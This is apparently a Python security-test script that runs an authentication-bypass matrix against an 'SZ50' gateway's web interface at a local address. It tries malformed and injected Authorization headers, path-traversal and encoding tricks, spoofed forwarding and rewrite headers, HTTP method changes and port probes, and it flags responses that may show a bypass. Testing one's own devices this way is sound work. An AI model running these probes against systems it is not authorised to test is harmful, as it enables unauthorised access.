#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SZ50 认证网关稳健性测试 —— 第一段：认证绕过矩阵"""
import http.client, base64, ssl, sys

HOST = "192.168.0.1"
PORT = 80
PROTECTED = "/webui/index.html"   # 拿一个真实受保护资源

def raw(path, method="GET", headers=None, body=None, port=None, http10=False, target=None):
    p = port or PORT
    c = http.client.HTTPConnection(HOST, p, timeout=6)
    tgt = target if target else path
    if http10:
        c._http_vsn = 10
        c._http_vsn_str = "HTTP/1.0"
    try:
        c.putrequest(method, tgt, skip_host=True, skip_accept_encoding=True)
        if headers:
            for k, v in headers:
                c.putheader(k, v)
        if not any(k.lower() == "host" for k, _ in (headers or [])):
            c.putheader("Host", HOST)
        c.endheaders(body)
        r = c.getresponse()
        data = r.read(400)
        return r.status, dict(r.getheaders()), data
    except Exception as e:
        return "ERR", {}, str(e).encode()
    finally:
        c.close()

def b64(s):
    return base64.b64encode(s.encode()).decode()

tests = []

# --- 1. 完全无认证 ---
tests.append(("无认证 /webui/index.html", dict(path=PROTECTED)))
tests.append(("无认证 /air-api/proxy", dict(path="/air-api/proxy")))

# --- 2. 畸形 / 边界 Authorization 头 ---
auth_variants = [
    ("裸 Basic", "Basic"),
    ("Basic 空", "Basic "),
    ("Basic 非base64", "Basic !!!notbase64!!!"),
    ("Basic 只有冒号", "Basic " + b64(":")),
    ("Basic 空用户空密码", "Basic " + b64("")),
    ("Basic admin:", "Basic " + b64("admin:")),
    ("Basic :admin", "Basic " + b64(":admin")),
    ("Basic 正确用户空密码", "Basic " + b64("admin:")),
    ("Basic 超长", "Basic " + "A" * 5000),
    ("Basic 前后空格", "  Basic " + b64("admin:admin") + "  "),
    ("basic 小写", "basic " + b64("admin:admin")),
    ("BASIC 大写", "BASIC " + b64("admin:admin")),
    ("Digest 假装", 'Digest username="admin", realm="SZ50 Admin", nonce="x", uri="/", response="00"'),
    ("Bearer token", "Bearer eyJhbGciOiJIUzI1NiJ9.e30.x"),
    ("Basic 带换行注入", "Basic " + b64("admin:admin") + "%0d%0aX-Inj: 1"),
    ("Basic+NUL", "Basic " + b64("admin:\x00admin")),
    ("Basic 用户名admin密码admin", "Basic " + b64("admin:admin")),
]
for name, val in auth_variants:
    tests.append((name, dict(path=PROTECTED, headers=[("Authorization", val)])))

# --- 3. 路径绕过（不带认证，看能不能绕过认证判定） ---
path_bypass = [
    "//webui/index.html",
    "/./webui/index.html",
    "/webui/./index.html",
    "/webui/../webui/index.html",
    "/%2e%2e/webui/index.html",
    "/webui%2findex.html",
    "/webui/index.html%00",
    "/webui/index.html;",
    "/webui/index.html%20",
    "/WEBUI/INDEX.HTML",
    "/Webui/Index.html",
    "/webui//index.html",
    "/webui/index.html/",
    "/webui/index.html?x=1",
    "/webui/index.html#frag",
    "/webui/",
    "/webui",
    "/air-api/proxy/../proxy",
    "/air-api//proxy",
    "/air-api/proxy%2f",
    "/./",
    "/../webui/index.html",
    "/%2Fwebui%2Findex.html",
    "/..;/webui/index.html",
    "/webui/..%2findex.html",
    " /webui/index.html",
    "/\t/webui/index.html",
]
for p in path_bypass:
    tests.append(("路径绕过 " + repr(p), dict(path=p)))

# --- 4. 绝对 URI / 畸形请求行 ---
tests.append(("绝对URI", dict(path="http://192.168.0.1/webui/index.html", target="http://192.168.0.1/webui/index.html")))
tests.append(("绝对URI-无认证-外站Host", dict(path=PROTECTED, target="http://evil.com/webui/index.html")))
tests.append(("* 请求", dict(path="*", method="OPTIONS")))

# --- 5. 方法绕过 ---
for m in ["HEAD", "POST", "PUT", "DELETE", "OPTIONS", "TRACE", "PATCH", "CONNECT"]:
    tests.append(("方法 " + m, dict(path=PROTECTED, method=m)))

# --- 6. 常见代理/重写头绕过 ---
hdr_bypass = [
    [("X-Forwarded-For", "127.0.0.1")],
    [("X-Forwarded-For", "192.168.0.1")],
    [("X-Real-IP", "127.0.0.1")],
    [("X-Original-URL", "/webui/index.html")],
    [("X-Rewrite-URL", "/webui/index.html")],
    [("X-Forwarded-Proto", "https")],
    [("X-Forwarded-Host", "127.0.0.1")],
    [("Client-IP", "127.0.0.1")],
    [("X-Custom-IP-Authorization", "127.0.0.1")],
    [("X-Originating-IP", "127.0.0.1")],
    [("X-Remote-IP", "127.0.0.1")],
    [("X-Remote-Addr", "127.0.0.1")],
    [("X-Client-IP", "127.0.0.1")],
    [("Forwarded", "for=127.0.0.1")],
    [("X-Forwarded-For", "127.0.0.1"), ("X-Original-URL", "/")],
]
for h in hdr_bypass:
    tests.append(("头绕过 " + h[0][0] + "=" + h[0][1], dict(path=PROTECTED, headers=h)))

# --- 7. HTTP/1.0 ---
tests.append(("HTTP/1.0 无认证", dict(path=PROTECTED, http10=True)))

# --- 8. 端口对照 ---
for p in [80, 8080, 18080, 7681, 443, 22, 21, 5555, 8081, 8000]:
    tests.append(("端口 %d 无认证 /" % p, dict(path="/", port=p)))

print("%-58s %-6s %-8s %s" % ("测试", "状态", "长度", "响应头/体摘要"))
print("-" * 110)
hits = []
for name, kw in tests:
    st, hd, body = raw(**kw)
    note = ""
    if st == 200 or st == 204:
        note = "*** 可能绕过 ***"
    hdr_s = ""
    if isinstance(hd, dict):
        keep = [k for k in hd if k.lower() in ("www-authenticate", "location", "allow", "server", "x-content-type-options", "content-type")]
        hdr_s = " ".join("%s=%s" % (k, hd[k]) for k in keep)
    txt = body[:60].decode("utf-8", "replace").replace("\r", " ").replace("\n", " ")
    print("%-58s %-6s %-8s %s | %s" % (name[:58], st, len(body), hdr_s[:60], txt[:60]))
    if st not in (401,) and isinstance(st, int):
        hits.append((name, st, txt[:80]))

print()
print("=== 非 401 的响应（需要人看） ===")
for h in hits:
    print(h)
